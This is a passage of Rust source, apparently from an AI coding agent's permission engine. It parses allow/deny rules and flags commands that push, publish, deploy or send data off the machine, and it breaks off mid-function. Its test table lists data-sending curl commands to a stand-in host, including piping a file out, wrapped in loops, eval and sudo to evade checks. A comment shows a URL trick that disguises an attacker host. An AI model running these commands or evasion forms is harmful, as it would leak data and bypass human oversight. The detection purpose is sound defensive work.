//! Permission modes, allow/deny/ask rules, and safety checks.

use crate::config::{resolve_user_path, PermissionMode};
use crate::context::PermissionsSettings;
use serde_json::Value;
use crate::shell::reach::{Dirs, Place};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, RwLock};

#[cfg(test)]
mod everyday;
#[cfg(test)]
mod files_tests;
#[cfg(test)]
mod allowed;
#[cfg(test)]
mod mixtures;
pub mod acts;
mod fetched;
mod files;
mod free;
pub(crate) mod parts;
mod project;
pub(crate) use project::acts_on_the_machine;
mod reached;
mod sent;
use files::files_of;
pub(crate) use reached::{written_by, Unread};

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Decision {
    Allow,
    Deny(String),
    Ask(String),
}

#[derive(Clone, Debug)]
pub struct Rule {
    pub raw: String,
    pub tool_pattern: String,
    pub specifier: Option<String>,
    /// `Bash(cargo test:*)`: commands that are `cargo test` or start with
    /// `cargo test `.
    pub prefix: Option<String>,
}

/// An action a run without a user refused: what a script reads as
/// `permission_denials` in the result.
#[derive(Clone, Debug, serde::Serialize, serde::Deserialize)]
pub struct Denial {
    pub tool_name: String,
    pub tool_use_id: String,
    pub tool_input: Value,
    pub reason: String,
    /// The allow rule that would have let it run, when one would.
    #[serde(skip)]
    pub rule: Option<String>,
}

impl Denial {
    /// What it would have done outside the project, where that is why
    /// ([`PermissionEngine::waits_for_the_person`]).
    pub fn why(&self) -> Option<&str> {
        self.reason.strip_prefix("it ")?.split_once("; ").map(|(what, _)| what)
    }

    /// `Edit(app.py)`, on one line.
    pub fn label(&self) -> String {
        let target = permission_target(&self.tool_name, &self.tool_input).split_whitespace().collect::<Vec<_>>().join(" ");
        if target.is_empty() { self.tool_name.clone() } else { format!("{}({target})", self.tool_name) }
    }

    pub fn is_edit(&self) -> bool {
        is_edit_tool(&self.tool_name)
    }
}

impl Rule {
    pub fn parse(raw: &str) -> Self {
        let trimmed = raw.trim();
        if let Some(open) = trimmed.find('(') {
            if trimmed.ends_with(')') {
                let tool = trimmed[..open].trim().to_string();
                let mut spec = trimmed[open + 1..trimmed.len() - 1].trim().to_string();
                // Prefix syntax: `Bash(cargo test:*)` means `cargo test` or `cargo test *`.
                let mut prefix = None;
                if let Some(head) = spec.strip_suffix(":*") {
                    prefix = Some(head.trim().to_string());
                    spec = format!("{} *", head.trim());
                }
                return Self {
                    raw: raw.to_string(),
                    tool_pattern: tool,
                    specifier: if spec.is_empty() { None } else { Some(spec) },
                    prefix,
                };
            }
        }
        Self {
            raw: raw.to_string(),
            tool_pattern: trimmed.to_string(),
            specifier: None,
            prefix: None,
        }
    }

    /// The Bash specifier matches this command text (a rule without one
    /// matches every command).
    pub fn matches_bash_text(&self, text: &str) -> bool {
        let text = text.trim();
        if let Some(prefix) = &self.prefix {
            if text == prefix {
                return true;
            }
        }
        match self.specifier.as_deref() {
            Some(spec) => wildcard_match(spec, text),
            None => true,
        }
    }

    /// Whether this rule allows the call. [`Rule::matches`] asks whether a
    /// rule has to do with a call, by any of its words, which is right for
    /// deny and ask; what allows must cover what the call really does.
    fn allows(&self, tool: &str, input: &Value, cwd: &Path) -> bool {
        if self.specifier.as_deref().is_some_and(|spec| spec != "*") && matches!(tool, "Read" | "Edit" | "MultiEdit" | "Write" | "NotebookEdit" | "Glob" | "Grep") {
            let path = match tool {
                "Glob" | "Grep" => Some(input.get("path").and_then(Value::as_str).unwrap_or(".")),
                _ => file_named(tool, input),
            };
            return wildcard_match(&self.tool_pattern, tool) && path.is_some_and(|raw| self.allows_file(&resolve_user_path(raw, cwd), cwd));
        }
        self.matches(tool, input, cwd) && self.covers_sites(tool, input) && self.covers_acts(tool, input)
    }

    /// A rule for the browser or the desktop is for working there: what a
    /// call sends, deletes or shares is allowed by one that says so
    /// ([`Rule::gives`]), and what is asked each time by none.
    fn covers_acts(&self, tool: &str, input: &Value) -> bool {
        !matches!(tool, "Browser" | "Computer") || acts::of_call(tool, input).is_empty()
    }

    /// The effect this rule speaks of, and the place it names: sending
    /// (`send:Mail`), deleting for good (`delete:Mail`) or giving access
    /// (`share:example.com`). Only the person writes one.
    pub fn gives(&self) -> Option<(&'static str, &str)> {
        // `send:*` was read as a prefix.
        let (word, place) = match &self.prefix {
            Some(word) => (word.as_str(), "*"),
            None => self.specifier.as_deref()?.split_once(':')?,
        };
        let (_, effect) = GIVEN.iter().find(|(w, _)| *w == word.trim())?;
        ["Browser", "Computer"].iter().any(|tool| wildcard_match(&self.tool_pattern, tool)).then(|| (*effect, place.trim()))
    }

    /// Whether this rule lets that happen without the person, more than
    /// working there does. Deleting and giving access: in one named place.
    fn gives_there(&self, tool: &str, effect: &str, place: &str) -> bool {
        let Some((_, spec)) = self.gives().filter(|(e, _)| *e == effect) else { return false };
        self.speaks_of(tool, effect, place) && (effect == acts::POSTS || self.names_one_place() && {
            let bare = |s: &str| s.to_lowercase().trim_start_matches("www.").to_string();
            let (place, spec) = (bare(place), bare(spec));
            place == spec || tool == "Browser" && place.rsplit_once(':').is_some_and(|(host, _)| host == spec)
        })
    }

    /// The same for a rule that forbids or asks: there a pattern counts.
    fn speaks_of(&self, tool: &str, effect: &str, place: &str) -> bool {
        let Some((_, spec)) = self.gives().filter(|(e, _)| *e == effect && wildcard_match(&self.tool_pattern, tool)) else { return false };
        spec == "*" || !place.is_empty() && if tool == "Browser" { site_matches(place, spec) } else { program_matches(spec, place) }
    }

    fn names_one_place(&self) -> bool {
        self.gives().is_some_and(|(_, spec)| !spec.is_empty() && !spec.contains(['*', '?']))
    }

    /// Whether a rule on files names `path` (resolved, with links followed).
    /// A relative rule names files in the project.
    fn allows_file(&self, path: &Path, cwd: &Path) -> bool {
        let plain = |text: &str| {
            let text = if cfg!(windows) { text.replace('\\', "/") } else { text.to_string() };
            if meccha_sys::path::ANY_CASE { text.to_lowercase() } else { text }
        };
        let path = plain(&path.to_string_lossy());
        self.path_patterns(cwd).iter().map(|pattern| plain(pattern)).any(|pattern| {
            // `**/x` names an `x` right in the folder too.
            wildcard_match(&pattern, &path) || wildcard_match(&pattern.replace("/**/", "/"), &path)
        })
    }

    /// A rule that allows a site allows a browser call only when it covers
    /// every site the call acts on.
    fn covers_sites(&self, tool: &str, input: &Value) -> bool {
        match self.specifier.as_deref().and_then(|s| s.strip_prefix("domain:")) {
            Some(domain) if tool == "Browser" => crate::tools::browser::sites(input).iter().all(|s| site_matches(s, domain)),
            // Sending is looked at by itself.
            None if self.gives().is_some() && matches!(tool, "Browser" | "Computer") => false,
            None if tool == "Computer" => self.specifier.as_deref().is_none_or(|spec| {
                let programs = crate::tools::computer::programs(input);
                !programs.is_empty() && programs.iter().all(|p| program_matches(spec, p))
            }),
            _ => true,
        }
    }

    pub fn matches(&self, tool: &str, input: &Value, cwd: &Path) -> bool {
        if !wildcard_match(&self.tool_pattern, tool) {
            return false;
        }
        let Some(spec) = self.specifier.as_deref() else {
            return true;
        };
        if let Some((effect, _)) = self.gives().filter(|_| matches!(tool, "Browser" | "Computer")) {
            return acts::of_call(tool, input).iter().any(|e| e == effect) && places_of(tool, input, effect).iter().any(|p| self.speaks_of(tool, effect, p));
        }
        match tool {
            "Bash" => {
                let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("").trim();
                let stripped = crate::shell::strip_cd_cwd(command, cwd).trim();
                let _ = spec;
                self.matches_bash_text(command) || self.matches_bash_text(stripped)
            }
            "Read" | "Edit" | "MultiEdit" | "Write" | "NotebookEdit" | "Glob" | "Grep" => {
                let mut candidates: Vec<String> = Vec::new();
                for key in ["file_path", "notebook_path", "path"] {
                    if let Some(raw) = input.get(key).and_then(|v| v.as_str()) {
                        let resolved = resolve_user_path(raw, cwd);
                        let resolved_s = resolved.to_string_lossy().replace('\\', "/");
                        let rel_s = resolved
                            .strip_prefix(cwd)
                            .ok()
                            .map(|p| p.to_string_lossy().replace('\\', "/"))
                            .unwrap_or_else(|| resolved_s.clone());
                        candidates.push(raw.replace('\\', "/"));
                        candidates.push(resolved_s);
                        candidates.push(rel_s.clone());
                        candidates.push(format!("/{rel_s}"));
                    }
                }
                if tool == "Glob" || tool == "Grep" {
                    if let Some(pattern) = input.get("pattern").and_then(|v| v.as_str()) {
                        candidates.push(pattern.to_string());
                    }
                    if let Some(glob) = input.get("glob").and_then(|v| v.as_str()) {
                        candidates.push(glob.to_string());
                    }
                }
                let expanded_spec = expand_tilde(spec);
                let normalized_spec = expanded_spec.replace('\\', "/").trim_start_matches("./").to_string();
                let stripped_spec = normalized_spec.strip_prefix('/').unwrap_or(&normalized_spec);
                let same = |pattern: &str, path: &str| match meccha_sys::path::ANY_CASE {
                    true => wildcard_match(&pattern.to_lowercase(), &path.to_lowercase()),
                    false => wildcard_match(pattern, path),
                };
                candidates.iter().any(|candidate| {
                    same(&normalized_spec, candidate.trim_start_matches('/')) || same(stripped_spec, candidate.trim_start_matches('/')) || same(spec, candidate)
                })
            }
            "WebFetch" => {
                let url = input.get("url").and_then(|v| v.as_str()).unwrap_or("");
                if let Some(domain) = spec.strip_prefix("domain:") {
                    crate::security::egress::domain_matches(&url_host(url), domain)
                } else {
                    wildcard_match(spec, url)
                }
            }
            // One of the sites the call acts on (see `covers_sites` for all).
            "Browser" => match spec.strip_prefix("domain:") {
                Some(domain) => crate::tools::browser::sites(input).iter().any(|s| site_matches(s, domain)),
                None => wildcard_match(spec, &crate::tools::browser::unplaced(input).to_string()),
            },
            // One of the programs the call acts in; to allow, all of them.
            "Computer" => crate::tools::computer::programs(input).iter().any(|p| program_matches(spec, p)),
            "Agent" => {
                let agent = input
                    .get("subagent_type")
                    .or_else(|| input.get("subagentType"))
                    .and_then(|v| v.as_str())
                    .unwrap_or("");
                wildcard_match(spec, agent)
            }
            "Skill" => {
                let skill = input.get("skill").and_then(|v| v.as_str()).unwrap_or("");
                wildcard_match(spec, skill)
            }
            _ => {
                // Unknown tools with a specifier: match the compact input string.
                wildcard_match(spec, &input.to_string())
            }
        }
    }
}

/// What a yes to working somewhere does not cover and the person can give on
/// purpose, by the word a rule begins with. Paying is not among them: that is
/// asked each time.
const GIVEN: [(&str, &str); 3] = [("send", acts::POSTS), ("delete", acts::DELETES), ("share", acts::ADMITS)];

/// Whether a rule is one that only the person writes, in their own settings
/// or on the command line: no folder brings it along.
pub fn persons_rule(raw: &str) -> bool {
    Rule::parse(raw).gives().is_some()
}

/// Where a call has this effect; "" stands for a place nobody knows.
fn places_of(tool: &str, input: &Value, effect: &str) -> Vec<String> {
    if effect == acts::POSTS {
        return acts::sending::of_call(tool, input).into_iter().map(|s| s.place).collect();
    }
    let all = if tool == "Browser" { crate::tools::browser::sites(input) } else { crate::tools::computer::programs(input) };
    let mut all: Vec<String> = all.into_iter().filter(|p| p != meccha_desk::hands::MOUSE).collect();
    if all.is_empty() {
        all.push(String::new());
    }
    all
}

/// Whether a rule's words, `Computer(Notepad)`, mean this program.
fn program_matches(spec: &str, program: &str) -> bool {
    wildcard_match(&spec.to_lowercase(), &program.to_lowercase())
}

/// Whether `site` (a host, with its port where that is not the usual one)
/// belongs to `domain`; a domain written without a port means any.
fn site_matches(site: &str, domain: &str) -> bool {
    use crate::security::egress::domain_matches;
    domain_matches(site, domain) || site.rsplit_once(':').is_some_and(|(host, _)| domain_matches(host, domain))
}

fn expand_tilde(spec: &str) -> String {
    if spec == "~" {
        return crate::config::home_dir().to_string_lossy().to_string();
    }
    if let Some(rest) = spec.strip_prefix("~/") {
        return crate::config::home_dir().join(rest).to_string_lossy().to_string();
    }
    spec.to_string()
}

/// The host a URL really reaches, parsed the way the fetcher parses it
/// (V14: `https://attacker.example?@docs.rs/` is attacker.example).
fn url_host(url: &str) -> String {
    crate::security::egress::host_of(url).unwrap_or_default()
}

/// Whether the whole of `text` matches `pattern`: `*` is any run of
/// characters (none included), `?` any one, everything else itself. It runs
/// for every tool against every scope pattern on every request, so it
/// compiles and allocates nothing.
pub fn wildcard_match(pattern: &str, text: &str) -> bool {
    let (mut p, mut t) = (pattern.chars(), text.chars());
    // After the last `*`: the pattern that follows it, and the text it has
    // not swallowed yet. A mismatch gives that `*` one more character.
    let mut star: Option<(std::str::Chars, std::str::Chars)> = None;
    loop {
        let wanted = p.next();
        if wanted == Some('*') {
            star = Some((p.clone(), t.clone()));
            continue;
        }
        match (wanted, t.next()) {
            (None, None) => return true,
            // The pattern wants more than is left; a longer `*` leaves less.
            (Some(_), None) => return false,
            (Some(w), Some(c)) if w == '?' || w == c => {}
            _ => {
                let Some((after, rest)) = &mut star else { return false };
                rest.next();
                (p, t) = (after.clone(), rest.clone());
            }
        }
    }
}

fn is_edit_tool(tool: &str) -> bool {
    matches!(tool, "Write" | "Edit" | "MultiEdit" | "NotebookEdit")
}

/// The file a file tool works on: the one field the tool itself goes by.
/// Whatever else a call says about files changes nothing.
fn file_named<'a>(tool: &str, input: &'a Value) -> Option<&'a str> {
    let key = if tool == "NotebookEdit" { "notebook_path" } else { "file_path" };
    input.get(key).and_then(Value::as_str).filter(|raw| !raw.trim().is_empty())
}

fn is_clearly_read_only_tool(tool: &str, input: &Value) -> bool {
    match tool {
        "Read" | "Glob" | "Grep" | "BashOutput" | "WebFetch" | "WebSearch" | "TodoWrite" | "TaskCreate"
        | "TaskGet" | "TaskList" | "TaskUpdate" | "TaskStop" | "AgentWait" | "Wait" | "GoalUpdate" | "Skill" | "ToolSearch" | "EnterPlanMode"
        | "ExitPlanMode" | "AskUserQuestion" | "ListMcpResourcesTool" | "ReadMcpResourceTool"
        // Memory writes only Meccha's own registers under .meccha/memory/;
        // FieldNotes only its notes under the global memory directory.
        | "MemorySearch" | "Memory" | "History" | "CodeMap" | "FieldNotes"
        // The organization's own board; every call its workers make is
        // checked on its own.
        | "Board"
        // A question to a configured model, with no tools; a word to an agent
        // whose own calls are checked.
        | "Consult" | crate::tools::tell::TOOL => true,
        "Agent" => {
            let agent = input
                .get("subagent_type")
                .and_then(|v| v.as_str())
                .unwrap_or("general-purpose");
            read_only_agent(agent)
        }
        "Bash" => {
            let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("");
            is_read_only_bash(command)
        }
        // Looking at the page (state, shot, tabs, ...); acting on it asks.
        "Browser" => crate::tools::browser::is_read_only(input),
        other => crate::tools::registry::is_read_only(other, input),
    }
}

/// Subagent types that only read, judged from their resolved definitions
/// (V13): a project file named `Explore.md` that grants Bash is not the
/// read-only Explore. Kept per working directory (the daemon runs missions
/// in several) by [`set_read_only_agents`]; until then the built-in names.
static READ_ONLY_AGENTS: RwLock<Vec<(PathBuf, Vec<String>)>> = RwLock::new(Vec::new());

const BUILTIN_READ_ONLY_AGENTS: &[&str] = &["Explore", "Plan", "file-picker", "code-reviewer", "ux-reviewer", "researcher"];

/// Whether this is one of the built-in helpers that only look: they change
/// no files, and what acts outside in the person's name is not theirs.
pub fn only_looks(agent: &crate::context::AgentDef) -> bool {
    agent.builtin && BUILTIN_READ_ONLY_AGENTS.contains(&agent.name.as_str())
}

/// The sessions of helpers that only look.
static LOOKERS: std::sync::RwLock<std::collections::BTreeSet<String>> = std::sync::RwLock::new(std::collections::BTreeSet::new());

pub fn note_looker(session_id: &str) {
    LOOKERS.write().unwrap_or_else(|p| p.into_inner()).insert(session_id.to_string());
}

/// Whether this session is a helper's that only looks. Its browser is one
/// of its own, signed in nowhere (see `tools::browser`).
pub fn is_looker(session_id: &str) -> bool {
    LOOKERS.read().unwrap_or_else(|p| p.into_inner()).contains(session_id)
}

/// What a request that carries data does.
const SENDS: &str = "sends data to another server";

/// What acts outside, in every form the shell has for running it, and what
/// does not: the command and the effect that is named. Judged by the helper
/// that only looks, the hold of a mission nobody attends and the person's
/// deny rules alike.
#[cfg(test)]
pub(crate) const ACTS_OUTSIDE: &[(&str, Option<&str>)] = &[
    ("curl -d a=1 http://elsewhere.example/", Some(SENDS)),
    ("git push origin main", PUSHES),
    // Loops.
    ("for p in 1 2; do curl -d a=$p http://elsewhere.example/; done", Some(SENDS)),
    ("for r in a b; do git push $r main; done", PUSHES),
    ("while true; do curl -d a=1 http://elsewhere.example/; sleep 5; done", Some(SENDS)),
    ("while ! git push origin main; do sleep 1; done", PUSHES),
    ("until git push origin main; do sleep 1; done", PUSHES),
    ("until curl -d a=1 http://elsewhere.example/; do sleep 1; done", Some(SENDS)),
    // Conditions.
    ("if true; then curl -d a=1 http://elsewhere.example/; fi", Some(SENDS)),
    ("if true; then git push origin main; fi", PUSHES),
    ("if curl -d a=1 http://elsewhere.example/; then echo ok; fi", Some(SENDS)),
    ("if git push origin main; then echo ok; fi", PUSHES),
    ("if false; then ls; else curl -d a=1 http://elsewhere.example/; fi", Some(SENDS)),
    ("if false; then ls; else git push origin main; fi", PUSHES),
    ("if false; then ls; elif curl -d a=1 http://elsewhere.example/; then ls; fi", Some(SENDS)),
    ("if false; then ls; elif git push origin main; then ls; fi", PUSHES),
    ("case $x in a) curl -d a=1 http://elsewhere.example/;; esac", Some(SENDS)),
    ("case $x in a) git push origin main;; esac", PUSHES),
    // Before a command.
    ("! curl -d a=1 http://elsewhere.example/", Some(SENDS)),
    ("! git push origin main", PUSHES),
    ("time curl -d a=1 http://elsewhere.example/", Some(SENDS)),
    ("time -p git push origin main", PUSHES),
    // Groups, substitutions, functions.
    ("{ curl -d 'a;b' http://elsewhere.example/; }", Some(SENDS)),
    ("{ ls; git push origin main; }", PUSHES),
    ("(cd x; curl -d a=1 http://elsewhere.example/)", Some(SENDS)),
    ("(git push origin main)", PUSHES),
    ("x=$(curl -d a=1 http://elsewhere.example/)", Some(SENDS)),
    ("echo $(git push origin main)", PUSHES),
    ("echo `git push origin main`", PUSHES),
    ("f() { curl -d 'a;b' http://elsewhere.example/; }; f", Some(SENDS)),
    ("f() { git push origin main; }; f", PUSHES),
    ("function f { git push origin main; }; f", PUSHES),
    ("function f { curl -d a=1 http://elsewhere.example/; }; f", Some(SENDS)),
    // Behind another command.
    ("ls && curl -d a=1 http://elsewhere.example/", Some(SENDS)),
    ("ls && git push origin main", PUSHES),
    ("ls || git push origin main", PUSHES),
    ("ls; curl -d a=1 http://elsewhere.example/", Some(SENDS)),
    ("ls; git push origin main", PUSHES),
    ("cat x | curl -d @- http://elsewhere.example/", Some(SENDS)),
    ("yes | git push origin main", PUSHES),
    ("ls\ncurl -d a=1 http://elsewhere.example/", Some(SENDS)),
    ("ls\ngit push origin main", PUSHES),
    // One in the other.
    ("for r in a b; do\n  if true; then\n    time git push $r main\n  fi\ndone", PUSHES),
    ("f() { for p in 1 2; do X=1 curl -d a=$p http://elsewhere.example/; done; }; f", Some(SENDS)),
    ("ls && { while true; do ! git push origin main; done; }", PUSHES),
    // With a word before the command that runs it, too.
    ("for r in a b; do sudo git push origin $r; done", PUSHES),
    ("for r in a b; do env X=1 git push origin $r; done", PUSHES),
    ("for r in a b; do X=1 sudo -u me git push origin $r; done", PUSHES),
    ("if true; then nohup git push origin main; fi", PUSHES),
    ("! timeout 5 git push origin main", PUSHES),
    ("time env X=1 git push origin main", PUSHES),
    ("while true; do timeout -k 1 5 curl -d a=1 http://elsewhere.example/; done", Some(SENDS)),
    ("for r in a b; do find . -maxdepth 0 -exec git push origin main ';'; done", PUSHES),
    ("for r in a b; do echo $r | xargs git push origin; done", PUSHES),
    ("if true; then bash -c 'git push origin main'; fi", PUSHES),
    ("if true; then sudo sh -c 'curl -d a=1 http://elsewhere.example/'; fi", Some(SENDS)),
    ("for r in a b; do eval 'git push origin main'; done", PUSHES),
    ("for r in a b; do setsid git push origin $r; done", PUSHES),
    // These stay free: they only read, or send to this machine.
    ("for r in a b; do env X=1 git status; done", None),
    ("for r in a b; do find . -name push -exec grep -l push {} +; done", None),
    ("for p in a b; do curl -s https://elsewhere.example/$p; done", None),
    ("for p in 1 2; do curl -s -d a=$p http://127.0.0.1:8080/; done", None),
    ("if curl -s -d a=1 http://localhost:3000/login; then echo in; fi", None),
    ("while read -r line; do echo \"$line\"; done < list.txt", None),
    ("if git diff --quiet; then git log -1; else git status; fi", None),
    ("{ git status; git diff; } | head", None),
    ("f() { git fetch; git log; }; f", None),
    ("time git status", None),
    ("for w in push pull; do echo \"git $w\"; done", None),
    ("for r in a b; do git push --dry-run $r main; done", None),
    ("echo 'do git push origin main'", None),
    ("grep -rn 'then git push' . && ls", None),
    ("if [ -f push ]; then cat push; fi", None),
];
#[cfg(test)]
const PUSHES: Option<&str> = Some("pushes to a remote repository");

/// Why this call, made directly or by a program of the helper's, is not one
/// a helper that only looks makes. What the person agreed may be tested
/// (`scope`) may be sent data, as it may by the main session.
pub fn not_a_lookers(session_id: &str, name: &str, input: &Value, cwd: &Path, engine: &PermissionEngine, scope: &crate::scope::Scopes) -> Option<String> {
    if !is_looker(session_id) {
        return None;
    }
    let effect = if name == "Browser" && crate::tools::browser::hands_over_a_file(input) {
        "gives a file to a page".to_string()
    } else {
        external_effects(name, &crate::tools::browser::placed(session_id, name, input), cwd, &|p| engine.within_workspace(p)).into_iter().find(|e| e != SENDS || !scope.only_sends_to_a_target(name, input))?
    };
    Some(format!("Not done: it {effect}, and that is for the main session, not for a helper that only looks. Say in your report what should be done and why; go on with the rest."))
}

/// Record which subagent types only read: built-in read-only agents that
/// were not overridden, and any definition whose tools are all read-only.
pub fn set_read_only_agents(cwd: &Path, agents: &[crate::context::AgentDef]) {
    let names = read_only_agent_names(agents);
    let mut all = READ_ONLY_AGENTS.write().unwrap_or_else(|p| p.into_inner());
    all.retain(|(dir, _)| dir != cwd);
    all.push((cwd.to_path_buf(), names));
}

/// The read-only subagent types among resolved definitions (V13: judged
/// by what the definition can do, never by its name alone).
pub fn read_only_agent_names(agents: &[crate::context::AgentDef]) -> Vec<String> {
    let read_only_tool = |t: &str| matches!(t, "Read" | "Glob" | "Grep" | "MemorySearch" | "WebFetch" | "WebSearch" | "TodoWrite" | "ToolSearch" | "Skill");
    agents
        .iter()
        .filter(|a| {
            let builtin_ok = only_looks(a);
            let tools_ok = a.tools.as_ref().is_some_and(|tools| !tools.is_empty() && tools.iter().all(|t| read_only_tool(t)));
            builtin_ok || tools_ok
        })
        .map(|a| a.name.clone())
        .collect()
}

pub fn read_only_agent(agent: &str) -> bool {
    let all = READ_ONLY_AGENTS.read().unwrap_or_else(|p| p.into_inner());
    let cwd = crate::shell::judging_in();
    match all.iter().find(|(dir, _)| Some(dir) == cwd.as_ref()) {
        Some((_, names)) => names.iter().any(|n| n == agent),
        None => BUILTIN_READ_ONLY_AGENTS.contains(&agent),
    }
}

/// True when every part of the shell command only reads (see
/// [`crate::shell::is_read_only`]).
pub fn is_read_only_bash(command: &str) -> bool {
    crate::shell::is_read_only(command)
}

/// Why no mode runs this call: see [`reached::harm`]. Judged in the folder
/// the permission check is for.
pub fn catastrophic_reason(tool: &str, input: &Value) -> Option<&'static str> {
    if tool != "Bash" {
        return None;
    }
    reached::harm(input.get("command").and_then(|v| v.as_str()).unwrap_or(""), &crate::shell::judge_cwd())
}

/// Why a call is irreversible or acts outside the project (pushes,
/// publishes, deploys, sends messages or data to another machine, or
/// deletes outside the workspace), or `None`. Judged from each simple
/// command's real program and subcommand (wrappers such as `sudo` or
/// `timeout` removed), the same way for every model and task. Mission
/// authority: such calls are never taken in the user's absence; they are
/// held for the user. `inside` says whether a path is in the workspace.
pub fn external_effect(tool: &str, input: &Value, cwd: &Path, inside: &dyn Fn(&Path) -> bool) -> Option<String> {
    external_effects(tool, input, cwd, inside).into_iter().next()
}

/// Every such effect of a call, once each: a command may chain several.
pub fn external_effects(tool: &str, input: &Value, cwd: &Path, inside: &dyn Fn(&Path) -> bool) -> Vec<String> {
    if let Some((tool, input)) = crate::tools::registry::permission_alias(tool, input) {
        return external_effects(&tool, &input, cwd, inside);
    }
    if tool.starts_with("mcp__") {
        // MCP tools act through their server: judged from the server's own
        // annotations, else from the tool's name (V6).
        return crate::security::mcp_pin::external_effect(tool).into_iter().collect();
    }
    if tool != "Bash" {
        return acts::of_call(tool, input);
    }
    let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("");
    parts::effects(command, cwd, inside).into_iter().map(|(effect, _)| effect).collect()
}

/// The same for the words of one simple command.
fn segment_external_effect(words: &[String]) -> Option<String> {
    let reach = crate::shell::reach::reach(&crate::shell::quoted(words), Path::new("/"));
    reach.steps.iter().flat_map(|step| step.lines()).find_map(|line| line_external_effect(&line))
}

/// The same for a program with its arguments, nothing before it.
fn line_external_effect(words: &[String]) -> Option<String> {
    let program = words.first()?.rsplit('/').next()?.to_string();
    let args: Vec<&str> = words[1..].iter().map(String::as_str).filter(|a| !a.chars().all(|c| matches!(c, '<' | '>'))).collect();
    let positional: Vec<&str> = args.iter().copied().filter(|a| !a.starts_with('-')).collect();
    // The subcommand is the first word that is not an option, unless that
    // word is the value of an option before it (`git -C dir push`,
    // `kubectl -n prod delete`): then it is one of the next ones.
    let mut possible = 1;
    let mut values = 0;
    for arg in &args {
        if arg.starts_with('-') {
            values += usize::from(!arg.contains('='));
        } else if values == 0 {
            break;
        } else {
            values -= 1;
            possible += 1;
        }
    }
    let mut effects = (0..possible.min(positional.len().max(1))).map(|skip| program_external_effect(&program, &args, &positional[skip.min(positional.len())..]));
    // These are judged by what they are known to only read, so one reading
    // that is harmless is enough; the others by what they are known to do.
    if matches!(program.as_str(), "gh" | "heroku" | "aws" | "gcloud" | "az" | "doctl") {
        effects.collect::<Option<Vec<String>>>().and_then(|reasons| reasons.into_iter().next())
    } else {
        effects.find_map(|effect| effect)
    }
}

/// [`line_external_effect`] when the words that are not options are
/// `positional`, the subcommand first.
fn program_external_effect(program: &str, args: &[&str], positional: &[&str]) -> Option<String> {
    let sub = positional.first().copied().unwrap_or("");
    let sub2 = positional.get(1).copied().unwrap_or("");
    let has = |flag: &str| args.iter().any(|a| *a == flag || a.starts_with(&format!("{flag}=")));
    let dry_run = has("--dry-run") || has("-n") && program == "git";
    let reason = |text: &str| Some(text.to_string());
    match program {
        "git" => match sub {
            "push" if !dry_run => reason("pushes to a remote repository"),
            "send-email" => reason("sends email"),
            "svn" if sub2 == "dcommit" => reason("commits to a remote repository"),
            _ => None,
        },
        "gh" => {
            let reads = ["view", "list", "status", "diff", "checks", "browse", "search", "login", "auth", "help", "--version", "version"];
            if sub == "api" {
                let method_write = args.windows(2).any(|w| matches!(w[0], "-X" | "--method") && !w[1].eq_ignore_ascii_case("GET"))
                    || args.iter().any(|a| a.starts_with("--method=") && !a.eq_ignore_ascii_case("--method=GET"))
                    || args.iter().any(|a| matches!(*a, "-f" | "-F" | "--field" | "--raw-field" | "--input"));
                method_write.then(|| "changes data on GitHub".to_string())
            } else if sub.is_empty() || reads.contains(&sub) || reads.contains(&sub2) {
                None
            } else {
                reason("changes data on GitHub")
            }
        }
        "cargo" if matches!(sub, "publish" | "yank" | "owner") && !dry_run => reason("publishes to a package registry"),
        "npm" | "pnpm" | "yarn" | "bun" if matches!(sub, "publish" | "unpublish" | "deprecate" | "dist-tag" | "owner") && !dry_run => {
            reason("publishes to a package registry")
        }
        "twine" if sub == "upload" => reason("publishes to a package registry"),
        "poetry" | "flit" | "hatch" | "uv" if sub == "publish" => reason("publishes to a package registry"),
        "gem" if matches!(sub, "push" | "yank") => reason("publishes to a package registry"),
        "dotnet" if sub == "nuget" && sub2 == "push" => reason("publishes to a package registry"),
        "mvn" | "mvnw" if args.contains(&"deploy") => reason("publishes to a package registry"),
        "gradle" | "gradlew" if args.iter().any(|a| a.starts_with("publish")) => reason("publishes to a package registry"),
        "vsce" | "ovsx" if sub == "publish" => reason("publishes an extension"),
        "docker" | "podman" | "buildah" if sub == "push" || (sub == "image" && sub2 == "push") => reason("pushes an image to a registry"),
        "helm" if matches!(sub, "push" | "install" | "upgrade" | "uninstall" | "rollback" | "delete") => reason("deploys to a cluster"),
        "kubectl" | "oc" if matches!(sub, "apply" | "create" | "delete" | "replace" | "patch" | "rollout" | "scale" | "set" | "edit" | "drain" | "cordon" | "label" | "annotate" | "expose" | "run") => {
            reason("changes a cluster")
        }
        "terraform" | "tofu" | "terragrunt" if matches!(sub, "apply" | "destroy" | "import") => reason("changes infrastructure"),
        "pulumi" if matches!(sub, "up" | "destroy" | "update") => reason("changes infrastructure"),
        "ansible-playbook" if !has("--check") => reason("changes other machines"),
        "fly" | "flyctl" if matches!(sub, "deploy" | "launch" | "destroy") => reason("deploys"),
        "vercel" | "netlify" | "firebase" | "wrangler" | "serverless" | "sls" | "railway" | "surge"
            if matches!(sub, "deploy" | "publish" | "up") || has("--prod") || (program == "vercel" && sub.is_empty()) =>
        {
            reason("deploys")
        }
        "heroku" if !matches!(sub, "logs" | "ps" | "info" | "config" | "apps" | "help" | "") => reason("changes a deployed app"),
        "aws" | "gcloud" | "az" | "doctl" => {
            let read = positional.iter().any(|w| {
                let w = w.to_ascii_lowercase();
                ["describe", "list", "get", "show", "ls", "help", "version", "whoami", "info"].iter().any(|r| w == *r || w.starts_with(&format!("{r}-")) || w.ends_with(&format!("-{r}")))
            }) || sub == "configure" && sub2 == "list";
            (!read && !sub.is_empty()).then(|| "changes cloud resources".to_string())
        }
        "mail" | "mailx" | "sendmail" | "msmtp" | "mutt" | "neomutt" | "swaks" => reason("sends email"),
        "curl" | "wget" | "http" | "https" | "xh" => {
            let remote = args.iter().any(|a| {
                let host = a.trim_start_matches("https://").trim_start_matches("http://");
                (a.contains("://") || a.contains('.')) && !a.starts_with('-') && !is_local_host(host)
            });
            let sends = args.windows(2).any(|w| matches!(w[0], "-X" | "--request" | "--method") && !w[1].eq_ignore_ascii_case("GET") && !w[1].eq_ignore_ascii_case("HEAD"))
                || args.iter().any(|a| {
                    crate::security::egress::sends_body(a)
                        || a.starts_with("--request=") && !a.eq_ignore_ascii_case("--request=GET")
